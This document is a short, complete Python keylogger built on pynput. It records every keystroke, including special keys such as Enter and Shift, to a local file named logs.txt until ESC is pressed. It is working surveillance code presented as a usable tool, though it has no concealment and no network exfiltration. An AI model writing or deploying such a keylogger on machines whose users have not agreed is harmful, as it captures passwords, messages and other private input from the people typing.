from pynput import keyboard

# File to save keystrokes
log_file = "logs.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(str(key.char))
    except AttributeError:
        # Special keys (Enter, Shift, etc.)
        with open(log_file, "a") as f:
            f.write(f" [{key}] ")

def on_release(key):
    if key == keyboard.Key.esc:
        # Stop listener with ESC
        return False

# Start listening
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

